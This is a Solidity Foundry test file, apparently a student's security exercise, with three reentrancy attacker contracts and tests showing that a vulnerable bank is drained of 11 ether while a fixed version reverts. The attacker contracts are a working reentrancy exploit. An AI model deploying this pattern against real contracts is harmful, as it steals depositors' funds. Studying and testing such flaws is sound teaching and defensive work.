// Nguyễn Thị Trà My_23127428
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {Bank as TaskBank} from "../task.sol";
import {Bank} from "./Bank.sol";
import {BankFixed} from "./BankFixed.sol";

/// Hop dong cua ke tan cong. Ban can viet phan con thieu.
contract BankAttacker {
    Bank public bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        // TODO: gui tien vao bank roi rut ra
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        // TODO: ham nay chay moi khi bank chuyen tien cho ke tan cong.
        if(address(bank).balance >= 1 ether)
            bank.withdraw();
    }
}

contract TaskBankAttacker {
    TaskBank public bank;

    constructor(TaskBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }
}

contract BankFixedAttacker {
    BankFixed public bank;

    constructor(BankFixed _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }
}

contract BankTest is Test {
    TaskBank taskBank;
    Bank bank;
    BankFixed bankFixed;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        taskBank = new TaskBank();
        bank = new Bank();
        bankFixed = new BankFixed();

        // Alice va Bob moi nguoi gui 5 ether, moi bank dang giu 10 ether
        vm.deal(alice, 20 ether);
        vm.deal(bob, 20 ether);
        vm.startPrank(alice);
        taskBank.deposit{value: 5 ether}();
        bank.deposit{value: 5 ether}();
        bankFixed.deposit{value: 5 ether}();
        vm.stopPrank();

        vm.startPrank(bob);
        taskBank.deposit{value: 5 ether}();
        bank.deposit{value: 5 ether}();        
        bankFixed.deposit{value: 5 ether}();
        vm.stopPrank();
    }

    function test_AttackWorksOnTask() public {
        TaskBankAttacker attacker = new TaskBankAttacker(taskBank);
        attacker.attack{value: 1 ether}();

        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(taskBank).balance, 0);
    }

    function test_AttackWorksOnVulnerable() public {
        BankAttacker attacker = new BankAttacker(bank);
        attacker.attack{value: 1 ether}();

        // TODO: kiem tra ke tan cong lay duoc nhieu hon 1 ether da gui
        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(bank).balance, 0);
    }

    // TODO: tạo test cho file đã fix lỗi
    function test_AttackFailsOnFixed() public{
        BankFixedAttacker attacker = new BankFixedAttacker(bankFixed);
        
        vm.expectRevert(bytes("Transfer failed"));
        attacker.attack{value: 1 ether}();

        assertEq(address(bankFixed).balance, 10 ether);
    }
}
